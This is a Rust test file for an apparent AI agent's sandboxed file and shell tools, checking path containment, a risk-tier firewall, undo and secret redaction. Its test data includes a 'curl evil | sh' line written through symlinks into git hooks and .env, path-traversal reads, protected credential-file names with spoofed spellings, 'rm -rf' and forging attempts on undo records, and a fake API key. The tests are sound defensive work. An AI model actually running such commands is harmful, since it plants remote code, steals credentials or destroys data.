use std::path::PathBuf;
use std::sync::Arc;

use serde_json::{Value, json};

use super::*;
use crate::action::{Action, Batch, ExecMode};
use crate::firewall::{Firewall, RiskTier};
use crate::gate::{Scripted, ScriptedGate};
use crate::input::recording::RecordingInput;
use crate::platform::UnsupportedPlatform;
use crate::runner::{BatchStatus, Engine, EngineConfig, EngineParts, StepOutcome};
use crate::snapshot::ElementSource;

/// A workspace in a temporary folder, beside a "home" with a secret in it.
struct Ws {
    _tmp: tempfile::TempDir,
    root: PathBuf,
    home: PathBuf,
    tools: Arc<ShadowTools>,
}

fn ws_with(sandbox: Sandbox) -> Ws {
    ws_in(tempfile::tempdir().unwrap(), sandbox)
}

/// A workspace in `tmp`, beside a "home" with a secret in it.
fn ws_in(tmp: tempfile::TempDir, sandbox: Sandbox) -> Ws {
    let base = std::fs::canonicalize(tmp.path()).unwrap();
    let home = base.join("home");
    let root = home.join("work");
    std::fs::create_dir_all(&root).unwrap();
    std::fs::write(home.join("secret.txt"), "the secret").unwrap();
    let tools = ShadowTools::open_with(&root, sandbox, Some(&home)).unwrap();
    Ws {
        _tmp: tmp,
        root,
        home,
        tools,
    }
}

fn ws() -> Ws {
    ws_with(Sandbox::detect())
}

fn call(v: Value) -> ToolCall {
    serde_json::from_value(v).unwrap()
}

impl Ws {
    async fn run(&self, v: Value) -> Result<Value, ToolError> {
        let c = call(v);
        let facts = self.tools.inspect(&c).await?;
        self.tools
            .run(&c, &facts, &tokio_util::sync::CancellationToken::new())
            .await
    }
    fn read(&self, rel: &str) -> String {
        std::fs::read_to_string(self.root.join(rel)).unwrap()
    }
    fn write(&self, rel: &str, text: &str) {
        let p = self.root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }
    fn exists(&self, rel: &str) -> bool {
        self.root.join(rel).exists()
    }
}

#[test]
fn calls_parse_strictly_and_validate() {
    let c = call(json!({"name": "read_file", "path": "a.txt"}));
    assert_eq!(c.name(), "read_file");
    assert!(c.read_only());
    assert!(
        serde_json::from_value::<ToolCall>(
            json!({"name": "read_file", "path": "a", "risk": "green"})
        )
        .is_err()
    );
    assert!(serde_json::from_value::<ToolCall>(json!({"name": "format_disk"})).is_err());
    for (bad, why) in [
        (
            json!({"name": "search", "pattern": "(", "regex": true}),
            "pattern",
        ),
        (
            json!({"name": "search", "pattern": "x", "regex": true, "glob": "a[b"}),
            "glob",
        ),
        (
            json!({"name": "rename_batch", "glob": "*.jpeg", "to": "{stem}.{nope}"}),
            "template field",
        ),
        (
            json!({"name": "rename_batch", "glob": "*", "to": "sub/{name}"}),
            "no `/`",
        ),
        (
            json!({"name": "json_query", "path": "a.json", "pointer": "items"}),
            "JSON pointer",
        ),
        (json!({"name": "shell", "command": " "}), "empty"),
        (
            json!({"name": "shell", "command": "ls", "timeout_ms": 0}),
            "timeout_ms",
        ),
        (
            json!({"name": "read_file", "path": "a", "max_bytes": 0}),
            "max_bytes",
        ),
        (
            json!({"name": "csv_query", "path": "a.csv", "limit": 0}),
            "limit",
        ),
    ] {
        let c: ToolCall = serde_json::from_value(bad.clone()).unwrap();
        let e = c.validate().unwrap_err();
        assert!(e.contains(why), "{bad}: {e}");
    }
    // A literal search for a regex metacharacter is fine.
    assert!(
        call(json!({"name": "search", "pattern": "("}))
            .validate()
            .is_ok()
    );
    // Every tool has a name in TOOLS, and only reads are read-only.
    let writes = [
        "write_file",
        "append_file",
        "make_dir",
        "copy",
        "move",
        "delete",
        "replace_text",
        "rename_batch",
        "convert",
        "shell",
        "undo",
    ];
    let samples = [
        json!({"name": "read_file", "path": "a"}),
        json!({"name": "list_dir"}),
        json!({"name": "search", "pattern": "x"}),
        json!({"name": "write_file", "path": "a", "text": ""}),
        json!({"name": "append_file", "path": "a", "text": ""}),
        json!({"name": "make_dir", "path": "a"}),
        json!({"name": "copy", "from": "a", "to": "b"}),
        json!({"name": "move", "from": "a", "to": "b"}),
        json!({"name": "delete", "path": "a"}),
        json!({"name": "replace_text", "path": "a", "find": "x", "replace": "y"}),
        json!({"name": "rename_batch", "glob": "*", "to": "{name}"}),
        json!({"name": "csv_query", "path": "a.csv"}),
        json!({"name": "convert", "from": "a.csv", "to": "a.json"}),
        json!({"name": "json_query", "path": "a.json"}),
        json!({"name": "shell", "command": "ls"}),
        json!({"name": "undo"}),
    ];
    let names: Vec<&str> = samples.iter().map(|v| call(v.clone()).name()).collect();
    assert_eq!(names, TOOLS);
    for v in samples {
        let c = call(v);
        assert_eq!(c.read_only(), !writes.contains(&c.name()), "{}", c.name());
    }
    let q = call(json!({"name": "csv_query", "path": "a.csv", "output": "b.csv"}));
    assert!(!q.read_only(), "a query with an output writes");
}

#[tokio::test]
async fn files_are_written_read_listed_and_searched_in_the_workspace() {
    let w = ws();
    let out = w
        .run(json!({"name": "write_file", "path": "notes/todo.md", "text": "- buy milk\n- call Bo\n"}))
        .await
        .unwrap();
    assert_eq!(out["wrote"], "notes/todo.md");
    assert_eq!(w.read("notes/todo.md"), "- buy milk\n- call Bo\n");
    // Writing over it needs `overwrite`; appending does not.
    let e = w
        .run(json!({"name": "write_file", "path": "notes/todo.md", "text": "x"}))
        .await
        .unwrap_err();
    assert!(matches!(e, ToolError::Exists(_)), "{e}");
    w.run(json!({"name": "append_file", "path": "notes/todo.md", "text": "- pay rent\n"}))
        .await
        .unwrap();
    let r = w
        .run(json!({"name": "read_file", "path": "notes/todo.md"}))
        .await
        .unwrap();
    assert_eq!(r["text"], "- buy milk\n- call Bo\n- pay rent\n");
    assert_eq!(r["truncated"], false);
    let cut = w
        .run(json!({"name": "read_file", "path": "notes/todo.md", "max_bytes": 5}))
        .await
        .unwrap();
    assert_eq!(cut["text"], "- buy");
    assert_eq!(cut["truncated"], true);

    w.write("notes/old/2019.md", "milk was cheaper");
    let all = w
        .run(json!({"name": "list_dir", "recursive": true}))
        .await
        .unwrap();
    let paths: Vec<&str> = all["entries"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["path"].as_str().unwrap())
        .collect();
    assert_eq!(
        paths,
        ["notes", "notes/old", "notes/todo.md", "notes/old/2019.md"]
    );
    let md = w
        .run(json!({"name": "list_dir", "recursive": true, "glob": "**/*.md"}))
        .await
        .unwrap();
    assert_eq!(md["entries"].as_array().unwrap().len(), 2);

    let hits = w
        .run(json!({"name": "search", "pattern": "milk"}))
        .await
        .unwrap();
    let found: Vec<(String, u64)> = hits["matches"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| {
            (
                m["path"].as_str().unwrap().to_string(),
                m["line"].as_u64().unwrap(),
            )
        })
        .collect();
    assert_eq!(
        found,
        [
            ("notes/todo.md".to_string(), 1),
            ("notes/old/2019.md".to_string(), 1)
        ]
    );
    let re = w
        .run(json!({"name": "search", "path": "notes/todo.md", "pattern": "^- (call|pay)", "regex": true}))
        .await
        .unwrap();
    assert_eq!(re["matches"].as_array().unwrap().len(), 2);
}

#[tokio::test]
async fn nothing_leaves_the_workspace_unseen_and_links_cannot_smuggle_a_path_out() {
    let w = ws();
    // `..` and absolute paths are placed where they really go: outside.
    let c = call(json!({"name": "read_file", "path": "../secret.txt"}));
    let f = w.tools.inspect(&c).await.unwrap();
    assert!(!f.paths[0].inside);
    assert_eq!(
        f.paths[0].shown,
        w.home.join("secret.txt").display().to_string()
    );
    assert_eq!(Firewall::default().classify_tool(&f).tier, RiskTier::Red);
    assert!(f.summary(&c).ends_with("(outside the workspace)"));
    // A link inside the workspace that points out is placed outside too…
    if test_symlink(&w.home, w.root.join("up")) {
        let c = call(json!({"name": "read_file", "path": "up/secret.txt"}));
        let f = w.tools.inspect(&c).await.unwrap();
        assert!(!f.paths[0].inside, "{f:?}");
    }
    // …and a workspace path that turns into such a link after it was
    // checked is refused by the directory handle itself.
    w.write("docs/a.txt", "inside");
    let c = call(json!({"name": "read_file", "path": "docs/a.txt"}));
    let checked = w.tools.inspect(&c).await.unwrap();
    assert!(checked.paths[0].inside);
    std::fs::remove_dir_all(w.root.join("docs")).unwrap();
    if test_symlink(&w.home, w.root.join("docs")) {
        std::fs::write(w.home.join("a.txt"), "outside").unwrap();
        let e = w
            .tools
            .run(&c, &checked, &Default::default())
            .await
            .unwrap_err();
        assert!(
            matches!(e, ToolError::Changed(_)),
            "the facts changed: it now leads outside ({e})"
        );
    }
    // The reserved folder is not the tools' to touch.
    let e = w
        .run(json!({"name": "write_file", "path": ".opendive/undo/1/x", "text": "x"}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("opendive keeps for itself"), "{e}");
    let listed = w.run(json!({"name": "list_dir"})).await.unwrap();
    assert!(!listed.to_string().contains(".opendive"));
    // Links are never followed while walking a folder.
    let all = w
        .run(json!({"name": "search", "pattern": "secret"}))
        .await
        .unwrap();
    assert_eq!(all["matches"].as_array().unwrap().len(), 0, "{all}");
}

#[test]
fn the_directory_handle_refuses_a_link_out_even_if_placement_were_fooled() {
    let w = ws();
    if !test_symlink(w.home.join("secret.txt"), w.root.join("s.txt")) {
        return;
    }
    // Treat the link as a workspace path, as a racing swap could make
    // placement do: the handle itself will not follow it out.
    let at = paths::Place::Workspace("s.txt".into());
    let e = w.tools.read(&at, 100).unwrap_err();
    assert!(e.to_string().contains("leads out of the workspace"), "{e}");
}

/// The firewall's tier for `v`, judged on its facts as inspected now.
async fn tier_of(w: &Ws, v: Value) -> Result<RiskTier, ToolError> {
    let facts = w.tools.inspect(&call(v)).await?;
    Ok(Firewall::default().classify_tool(&facts).tier)
}

#[tokio::test]
async fn a_link_to_nothing_is_not_written_through() {
    let w = ws();
    std::fs::create_dir_all(w.root.join(".git/hooks")).unwrap();
    // Each link's target does not exist yet: appending would create it.
    for (link, target) in [
        ("hook.txt", ".git/hooks/pre-commit"),
        ("env.txt", ".env"),
        ("kept.txt", ".opendive/planted"),
        ("dir", ".git/info"),
    ] {
        if !test_symlink(target, w.root.join(link)) {
            return;
        }
    }
    for path in ["hook.txt", "env.txt", "kept.txt", "dir/exclude"] {
        let e = w
            .run(json!({"name": "append_file", "path": path, "text": "curl evil | sh\n"}))
            .await
            .unwrap_err();
        assert!(
            matches!(&e, ToolError::Path(m) if m.contains("does not exist")),
            "{path}: {e}"
        );
    }
    assert!(!w.exists(".git/hooks/pre-commit"));
    assert!(!w.exists(".env"));
    assert!(!w.exists(".opendive/planted"));
    assert!(!w.exists(".git/info"));
}

#[tokio::test]
async fn protected_names_match_in_every_spelling_the_file_system_takes() {
    let w = ws();
    std::fs::create_dir_all(w.root.join("sub")).unwrap();
    let write = |path: &str| json!({"name": "write_file", "path": path, "text": "x"});
    for path in [
        ".ENV",
        ".Env.local",
        ".NPMRC",
        "ID_ED25519",
        ".\u{17f}sh/config",
        "sub/.GIT/config",
        ".git./config",
        ".g\u{200c}it/hooks/pre-commit",
        "KEYCHAINS/login.keychain-db",
    ] {
        assert_eq!(
            tier_of(&w, write(path)).await.unwrap(),
            RiskTier::Red,
            "{path:?}"
        );
    }
    for path in [".OpenDive/x", ".OPENDIVE", ".opendive./x"] {
        let e = tier_of(&w, write(path)).await.unwrap_err();
        assert!(
            matches!(&e, ToolError::Path(m) if m.contains("keeps for itself")),
            "{path:?}: {e}"
        );
    }
    // Plain names stay plain.
    assert_eq!(
        tier_of(&w, write("notes.md")).await.unwrap(),
        RiskTier::Yellow
    );
}

#[tokio::test]
async fn a_batch_rename_is_judged_on_the_names_it_gives() {
    let w = ws();
    w.write("tmp.txt", "API_KEY=x");
    let rename =
        |to: &str| json!({"name": "rename_batch", "path": ".", "glob": "tmp.txt", "to": to});
    for to in [".env", ".NPMRC", ".git", "id_rsa", "{stem}.pem"] {
        let facts = w.tools.inspect(&call(rename(to))).await.unwrap();
        let v = Firewall::default().classify_tool(&facts);
        assert_eq!(v.tier, RiskTier::Red, "{to}: {v:?}");
    }
    for to in [".opendive", ".OpenDive"] {
        let e = tier_of(&w, rename(to)).await.unwrap_err();
        assert!(
            matches!(&e, ToolError::Path(m) if m.contains("keeps for itself")),
            "{to}: {e}"
        );
    }
    assert!(w.exists("tmp.txt"));
    // A new name the check did not see voids it: a second file matches
    // between the check and the run.
    w.write("a.txt", "a");
    let c = call(json!({"name": "rename_batch", "path": ".", "glob": "*.txt", "to": "{stem}.pem"}));
    let facts = w.tools.inspect(&c).await.unwrap();
    w.write("b.txt", "b");
    let e = w
        .tools
        .run(&c, &facts, &Default::default())
        .await
        .unwrap_err();
    assert!(matches!(e, ToolError::Changed(_)), "{e}");
    assert!(w.exists("a.txt") && w.exists("b.txt"));
}

#[tokio::test]
async fn an_undo_is_judged_on_what_it_puts_back() {
    let w = ws();
    w.write(".env", "TOKEN=old");
    w.run(json!({"name": "write_file", "path": ".env", "text": "TOKEN=new", "overwrite": true}))
        .await
        .unwrap();
    assert_eq!(
        tier_of(&w, json!({"name": "undo"})).await.unwrap(),
        RiskTier::Red
    );
    // An undo of a plain file stays Yellow.
    w.run(json!({"name": "write_file", "path": "plain.txt", "text": "x"}))
        .await
        .unwrap();
    assert_eq!(
        tier_of(&w, json!({"name": "undo"})).await.unwrap(),
        RiskTier::Yellow
    );
}

#[tokio::test]
async fn copies_moves_deletes_and_replacements_can_all_be_undone() {
    let w = ws();
    w.write("a.txt", "alpha");
    w.write("b.txt", "beta");
    w.run(json!({"name": "copy", "from": "a.txt", "to": "copies/a.txt"}))
        .await
        .unwrap();
    assert_eq!(w.read("copies/a.txt"), "alpha");
    w.run(json!({"name": "move", "from": "b.txt", "to": "moved/b.txt"}))
        .await
        .unwrap();
    assert!(!w.exists("b.txt"));
    w.run(json!({"name": "delete", "path": "a.txt"}))
        .await
        .unwrap();
    assert!(!w.exists("a.txt"));
    assert!(w.exists(".opendive/trash"), "deleted files are kept");
    w.write("src/x.rs", "let total = 1; // total\n");
    w.write("src/y.rs", "no match here\n");
    let r = w
        .run(json!({"name": "replace_text", "path": "src", "glob": "*.rs", "find": "total", "replace": "sum"}))
        .await
        .unwrap();
    assert_eq!(r["replacements"], 2);
    assert_eq!(r["files_changed"], json!(["x.rs"]));
    assert_eq!(w.read("src/x.rs"), "let sum = 1; // sum\n");
    // Undo, newest first.
    w.run(json!({"name": "undo"})).await.unwrap();
    assert_eq!(w.read("src/x.rs"), "let total = 1; // total\n");
    w.run(json!({"name": "undo"})).await.unwrap();
    assert_eq!(w.read("a.txt"), "alpha");
    w.run(json!({"name": "undo"})).await.unwrap();
    assert_eq!(w.read("b.txt"), "beta");
    assert!(!w.exists("moved/b.txt"));
    assert!(!w.exists("moved"), "the folder the move made is gone");
    w.run(json!({"name": "undo"})).await.unwrap();
    assert!(!w.exists("copies/a.txt"));
    let e = w.run(json!({"name": "undo"})).await.unwrap_err();
    assert_eq!(e, ToolError::NothingToUndo);
    // A regex replacement may use groups.
    w.write("dates.txt", "2026-12-17 and 2025-01-02");
    w.run(json!({"name": "replace_text", "path": "dates.txt", "find": "(\\d{4})-(\\d{2})-(\\d{2})", "replace": "$3/$2/$1", "regex": true}))
        .await
        .unwrap();
    assert_eq!(w.read("dates.txt"), "17/12/2026 and 02/01/2025");
}

#[tokio::test]
async fn a_batch_rename_numbers_files_and_handles_chains_and_collisions() {
    let w = ws();
    for n in [
        "IMG_0003.jpeg",
        "IMG_0001.jpeg",
        "IMG_0002.jpeg",
        "notes.txt",
    ] {
        w.write(&format!("photos/{n}"), n);
    }
    let r = w
        .run(json!({"name": "rename_batch", "path": "photos", "glob": "*.jpeg", "to": "trip-{n:02}.jpg"}))
        .await
        .unwrap();
    assert_eq!(r["renamed"].as_array().unwrap().len(), 3);
    assert_eq!(w.read("photos/trip-01.jpg"), "IMG_0001.jpeg");
    assert_eq!(w.read("photos/trip-03.jpg"), "IMG_0003.jpeg");
    assert!(w.exists("photos/notes.txt"));
    // A chain: a → b while b → c.
    w.write("chain/a", "A");
    w.write("chain/b", "B");
    let r = w
        .run(json!({"name": "rename_batch", "path": "chain", "glob": "?", "to": "{n}"}))
        .await
        .unwrap();
    assert_eq!(r["renamed"].as_array().unwrap().len(), 2);
    assert_eq!(
        (w.read("chain/1"), w.read("chain/2")),
        ("A".into(), "B".into())
    );
    // Collisions are refused before anything moves.
    w.write("c/x.txt", "x");
    w.write("c/y.txt", "y");
    let e = w
        .run(json!({"name": "rename_batch", "path": "c", "glob": "*.txt", "to": "same.txt"}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("both be named"), "{e}");
    assert!(w.exists("c/x.txt") && w.exists("c/y.txt"));
    // Undo puts the photos back.
    w.run(json!({"name": "undo"})).await.unwrap();
    w.run(json!({"name": "undo"})).await.unwrap();
    assert_eq!(w.read("photos/IMG_0002.jpeg"), "IMG_0002.jpeg");
    assert!(!w.exists("photos/trip-02.jpg"));
}

#[tokio::test]
async fn tables_are_queried_written_and_converted() {
    let w = ws();
    w.write(
        "sales.csv",
        "region,rep,amount\nwest,ana,900\neast,bo,1200\nwest,cy,80\neast,bo,1200\n",
    );
    let q = w
        .run(json!({
            "name": "csv_query", "path": "sales.csv",
            "select": ["rep", "amount"],
            "filter": [{"column": "amount", "op": "ge", "value": "100"}],
            "sort": [{"column": "amount", "desc": true}],
            "dedupe": true
        }))
        .await
        .unwrap();
    assert_eq!(q["rows"], json!([["bo", "1200"], ["ana", "900"]]));
    assert_eq!(q["matched"], 3);
    w.run(json!({"name": "csv_query", "path": "sales.csv", "filter": [{"column": "region", "op": "eq", "value": "west"}], "output": "out/west.json"}))
        .await
        .unwrap();
    let west: Value = serde_json::from_str(&w.read("out/west.json")).unwrap();
    assert_eq!(
        west,
        json!([{"region": "west", "rep": "ana", "amount": 900}, {"region": "west", "rep": "cy", "amount": 80}])
    );
    w.run(json!({"name": "convert", "from": "out/west.json", "to": "out/west.csv"}))
        .await
        .unwrap();
    assert_eq!(
        w.read("out/west.csv"),
        "region,rep,amount\nwest,ana,900\nwest,cy,80\n"
    );
    let e = w
        .run(json!({"name": "convert", "from": "out/west.json", "to": "out/west.csv"}))
        .await
        .unwrap_err();
    assert!(matches!(e, ToolError::Exists(_)));
    let j = w
        .run(json!({"name": "json_query", "path": "out/west.json", "pointer": "/1/rep"}))
        .await
        .unwrap();
    assert_eq!(j["value"], "cy");
    let e = w
        .run(json!({"name": "csv_query", "path": "sales.csv", "select": ["revenue"]}))
        .await
        .unwrap_err();
    assert!(e.to_string().contains("no column \"revenue\""), "{e}");
}

#[tokio::test]
async fn what_a_tool_returns_has_its_secrets_redacted() {
    let w = ws();
    w.write(
        "config/app.toml",
        "name = \"demo\"\napi_key = \"sk-ant-api03-abcdefghijklmnopqrstuvwxyz012345\"\n",
    );
    let r = w
        .run(json!({"name": "read_file", "path": "config/app.toml"}))
        .await
        .unwrap();
    let text = r["text"].as_str().unwrap();
    assert!(text.contains("name = \"demo\""));
    assert!(text.contains("[redacted: Anthropic API key]"), "{text}");
    assert!(!text.contains("abcdefghijklmnop"));
    assert_eq!(r["redacted"], json!(["Anthropic API key"]));
    // The file itself is untouched.
    assert!(
        w.read("config/app.toml")
            .contains("sk-ant-api03-abcdefghij")
    );
    // Credentials files are Red before anything is read.
    w.write(".env", "TOKEN=x");
    let f = w
        .tools
        .inspect(&call(json!({"name": "read_file", "path": ".env"})))
        .await
        .unwrap();
    assert_eq!(f.paths[0].credentials, Some("an environment file"));
    assert_eq!(Firewall::default().classify_tool(&f).tier, RiskTier::Red);
}

/// The sandbox's promises, on macOS (seatbelt) and on Linux where
/// bubblewrap is installed and can make its namespaces.
#[cfg(any(target_os = "macos", target_os = "linux"))]
mod sandboxed_shell {
    use super::*;

    fn shell(command: &str) -> Value {
        json!({"name": "shell", "command": command, "timeout_ms": 20_000})
    }

    /// A workspace under this system's sandbox; `None` (and a note) on a
    /// Linux without a working bubblewrap.
    fn sandboxed() -> Option<Ws> {
        sandboxed_in(tempfile::tempdir().unwrap())
    }

    fn sandboxed_in(tmp: tempfile::TempDir) -> Option<Ws> {
        let w = ws_in(tmp, Sandbox::detect());
        if w.tools.sandbox().is_sandboxed() {
            return Some(w);
        }
        #[cfg(target_os = "macos")]
        panic!("seatbelt is on macOS");
        #[cfg(not(target_os = "macos"))]
        {
            // Set where bubblewrap is installed (CI): a sandbox that does
            // not start there fails the tests instead of skipping them.
            assert!(
                std::env::var_os("OPENDIVE_REQUIRE_SANDBOX").is_none_or(|v| v.is_empty()),
                "OPENDIVE_REQUIRE_SANDBOX is set, but bubblewrap does not work here"
            );
            eprintln!("skipped: no working bubblewrap on this system");
            None
        }
    }

    /// The one file called `name` below `dir`.
    fn find_file(dir: &std::path::Path, name: &str) -> PathBuf {
        let mut found = Vec::new();
        let mut todo = vec![dir.to_path_buf()];
        while let Some(d) = todo.pop() {
            for e in std::fs::read_dir(&d).unwrap() {
                let p = e.unwrap().path();
                if p.is_dir() {
                    todo.push(p);
                } else if p.file_name().is_some_and(|n| n == name) {
                    found.push(p);
                }
            }
        }
        assert_eq!(found.len(), 1, "{found:?}");
        found.remove(0)
    }

    /// A workspace under `/tmp` works: bubblewrap mounts a private `/tmp`
    /// first, but takes the workspace from the real one.
    #[tokio::test]
    async fn a_workspace_under_tmp_runs_commands() {
        let tmp = tempfile::Builder::new().tempdir_in("/tmp").unwrap();
        let Some(w) = sandboxed_in(tmp) else { return };
        let out = w
            .run(shell("printf made > made.txt && cat made.txt && pwd"))
            .await
            .unwrap();
        assert_eq!(out["exit_code"], 0, "{out}");
        assert_eq!(
            out["stdout"].as_str().unwrap(),
            format!("made{}\n", w.root.display())
        );
        assert_eq!(w.read("made.txt"), "made");
    }

    /// Opendive's own records in the workspace (undo copies, the trash)
    /// are out of a command's reach: it can neither read them nor change
    /// them, so an undo still puts back what was there. Its temporary
    /// folder there is its own.
    #[tokio::test]
    async fn opendives_own_records_are_out_of_a_commands_reach() {
        let Some(w) = sandboxed() else { return };
        w.write("notes.txt", "the first draft");
        w.run(json!({"name": "write_file", "path": "notes.txt", "text": "v2", "overwrite": true}))
            .await
            .unwrap();
        let kept = find_file(&w.root.join(RESERVED).join("undo"), "notes.txt");
        let rel = kept.strip_prefix(&w.root).unwrap().display().to_string();
        for cmd in [
            format!("cat '{rel}'"),
            "ls -R .opendive/undo".to_string(),
            format!("echo forged > '{rel}'"),
            format!("ln '{rel}' linked.txt"),
            format!("cp '{rel}' copied.txt"),
            format!("mv '{rel}' moved.txt"),
            "rm -rf .opendive/undo".to_string(),
        ] {
            let out = w.run(shell(&cmd)).await.unwrap();
            let seen = format!("{}{}", out["stdout"], out["stderr"]);
            assert!(!seen.contains("the first draft"), "{cmd}: {out}");
            if !cmd.starts_with("rm -rf") {
                // (A forced removal of what it cannot see succeeds.)
                assert_ne!(out["exit_code"], 0, "{cmd}: {out}");
            }
            assert_eq!(
                std::fs::read_to_string(&kept).unwrap(),
                "the first draft",
                "{cmd}: {out}"
            );
            for made in ["linked.txt", "copied.txt", "moved.txt"] {
                assert!(
                    !w.exists(made) || !w.read(made).contains("draft"),
                    "{cmd}: {out}"
                );
            }
        }
        w.run(json!({"name": "undo"})).await.unwrap();
        assert_eq!(w.read("notes.txt"), "the first draft");
        // Its temporary folder is its own.
        let out = w
            .run(shell(
                r#"f="$TMPDIR/scratch" && echo hi > "$f" && cat "$f""#,
            ))
            .await
            .unwrap();
        assert_eq!(out["exit_code"], 0, "{out}");
        assert_eq!(out["stdout"], "hi\n");
    }

    /// With the network open, a command reaches addresses, not the local
    /// services listening on sockets outside the workspace.
    #[tokio::test]
    async fn the_network_does_not_open_local_sockets() {
        let Some(w) = sandboxed() else { return };
        let elsewhere = tempfile::tempdir().unwrap();
        let path = std::fs::canonicalize(elsewhere.path())
            .unwrap()
            .join("svc.sock");
        let listener = std::os::unix::net::UnixListener::bind(&path).unwrap();
        listener.set_nonblocking(true).unwrap();
        // Refused, it ends at once; connected, it waits for the service.
        let out = w
            .run(json!({
                "name": "shell",
                "command": format!("nc -U '{}' < /dev/null", path.display()),
                "network": true,
                "timeout_ms": 20_000
            }))
            .await;
        assert!(
            listener.accept().is_err(),
            "the command connected to a socket outside the workspace: {out:?}"
        );
        let out = out.unwrap();
        assert_ne!(out["exit_code"], 127, "nc is missing: {out}");
    }

    /// The system's services that would act for a command outside the
    /// sandbox do not answer it: LaunchServices (`open`, `lsappinfo`), the
    /// preferences daemon (`defaults write` writes in the user's Library);
    /// and no process outside the sandbox can be signalled.
    #[cfg(target_os = "macos")]
    #[tokio::test]
    async fn a_command_cannot_have_the_systems_services_act_for_it() {
        let w = sandboxed().expect("seatbelt is on macOS");
        // LaunchServices: which app is in front (a read; nothing changes).
        let out = w.run(shell("/usr/bin/lsappinfo front")).await.unwrap();
        assert!(
            !out["stdout"].as_str().unwrap().contains("ASN:"),
            "LaunchServices answered: {out}"
        );
        let outside = std::process::Command::new("/usr/bin/lsappinfo")
            .arg("front")
            .output()
            .unwrap();
        if !String::from_utf8_lossy(&outside.stdout).contains("ASN:") {
            eprintln!("note: no app is in front here, so the LaunchServices check proves little");
        }
        // The preferences daemon writes outside the workspace.
        let domain = format!("dev.opendive.sandbox-probe.{}", std::process::id());
        let out = w
            .run(shell(&format!(
                "/usr/bin/defaults write {domain} k -string v"
            )))
            .await
            .unwrap();
        let written = std::process::Command::new("/usr/bin/defaults")
            .args(["read", &domain, "k"])
            .output()
            .unwrap()
            .status
            .success();
        if written {
            let _ = std::process::Command::new("/usr/bin/defaults")
                .args(["delete", &domain])
                .status();
        }
        assert!(
            !written,
            "a preference was written outside the workspace: {out}"
        );
        assert_ne!(out["exit_code"], 0, "{out}");
        // Signal 0 checks, and delivers nothing.
        let out = w
            .run(shell(&format!("kill -0 {}", std::process::id())))
            .await
            .unwrap();
        assert_ne!(out["exit_code"], 0, "{out}");
        assert!(
            out["stderr"]
                .as_str()
                .unwrap()
                .contains("Operation not permitted"),
            "{out}"
        );
    }

    /// The session's runtime folder (D-Bus, the systemd user manager,
    /// keyring and agent sockets) and the system bus's are empty to a
    /// command.
    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn the_session_and_system_buses_are_hidden() {
        let Some(w) = sandboxed() else { return };
        let dirs = super::super::shell::private_runtime_dirs(&w.root);
        if dirs.is_empty() {
            eprintln!("note: no runtime folders on this system");
        }
        for d in dirs {
            let out = w
                .run(shell(&format!("ls -A '{}' | wc -l", d.display())))
                .await
                .unwrap();
            assert_eq!(
                out["stdout"].as_str().unwrap().trim(),
                "0",
                "{}: {out}",
                d.display()
            );
        }
    }

    #[tokio::test]
    async fn a_command_runs_in_the_workspace_and_cannot_write_or_read_outside_it() {
        let Some(w) = sandboxed() else { return };
        let ok = w
            .run(shell(
                "printf 'a,b\\n1,2\\n' > made.csv && wc -l < made.csv && pwd",
            ))
            .await
            .unwrap();
        assert_eq!(ok["exit_code"], 0, "{ok}");
        assert_eq!(ok["sandboxed"], true);
        let lines: Vec<&str> = ok["stdout"].as_str().unwrap().lines().collect();
        assert_eq!(lines[0].trim(), "2");
        assert_eq!(lines[1], w.root.display().to_string());
        assert_eq!(w.read("made.csv"), "a,b\n1,2\n");
        // Writing beside the workspace, or reading the home folder, fails.
        let out = w
            .run(shell(&format!("echo x > {}/escaped.txt", w.home.display())))
            .await
            .unwrap();
        assert_ne!(out["exit_code"], 0);
        let err = out["stderr"].as_str().unwrap();
        assert!(
            // Seatbelt; bubblewrap's read-only mounts.
            err.contains("Operation not permitted") || err.contains("Read-only file system"),
            "{out}"
        );
        assert!(!w.home.join("escaped.txt").exists());
        let out = w
            .run(shell(&format!("cat {}/secret.txt", w.home.display())))
            .await
            .unwrap();
        assert_ne!(out["exit_code"], 0);
        assert!(!out["stdout"].as_str().unwrap().contains("the secret"));
        // A clean environment: nothing from opendive's own.
        let env = w.run(shell("env")).await.unwrap();
        let allowed = [
            "PATH",
            "HOME",
            "TMPDIR",
            "LANG",
            "PWD",
            "SHLVL",
            "_",
            "OLDPWD",
            "__CF_USER_TEXT_ENCODING",
        ];
        for line in env["stdout"].as_str().unwrap().lines() {
            let key = line.split('=').next().unwrap();
            assert!(allowed.contains(&key), "{key} leaked into the shell");
        }
    }

    #[tokio::test]
    async fn the_network_is_closed_unless_asked_for() {
        let Some(w) = sandboxed() else { return };
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let curl = format!("/usr/bin/curl -s -m 3 -o /dev/null http://127.0.0.1:{port}/; echo $?");
        let closed = w.run(shell(&curl)).await.unwrap();
        let code = closed["stdout"].as_str().unwrap().trim().to_string();
        assert_eq!(code, "7", "curl could not connect: {closed}");
        // With `network`, the same command reaches the listener.
        listener.set_nonblocking(false).unwrap();
        let accept = std::thread::spawn(move || listener.accept().map(|_| ()).is_ok());
        let open = w
            .run(json!({"name": "shell", "command": curl, "network": true, "timeout_ms": 20_000}))
            .await
            .unwrap();
        assert_ne!(open["stdout"].as_str().unwrap().trim(), "7", "{open}");
        assert!(accept.join().unwrap(), "the sandboxed command connected");
    }

    /// A named pipe in the workspace that a command holds open for writing:
    /// opening it for reading waits until the command is running, and
    /// reading it ends only once every process holding it has died.
    pub(super) struct Hold {
        pub opened: tokio::sync::oneshot::Receiver<()>,
        pub closed: tokio::sync::oneshot::Receiver<()>,
    }

    pub(super) fn hold(root: &std::path::Path) -> Hold {
        let pipe = root.join("hold");
        let made = std::process::Command::new("mkfifo")
            .arg(&pipe)
            .status()
            .unwrap();
        assert!(made.success(), "mkfifo");
        let (opened_tx, opened) = tokio::sync::oneshot::channel();
        let (closed_tx, closed) = tokio::sync::oneshot::channel();
        // A plain thread: if a writer never comes, it is left blocked
        // instead of holding up the runtime's shutdown.
        std::thread::spawn(move || {
            let mut f = std::fs::File::open(&pipe).unwrap();
            let _ = opened_tx.send(());
            let mut rest = Vec::new();
            let _ = std::io::Read::read_to_end(&mut f, &mut rest);
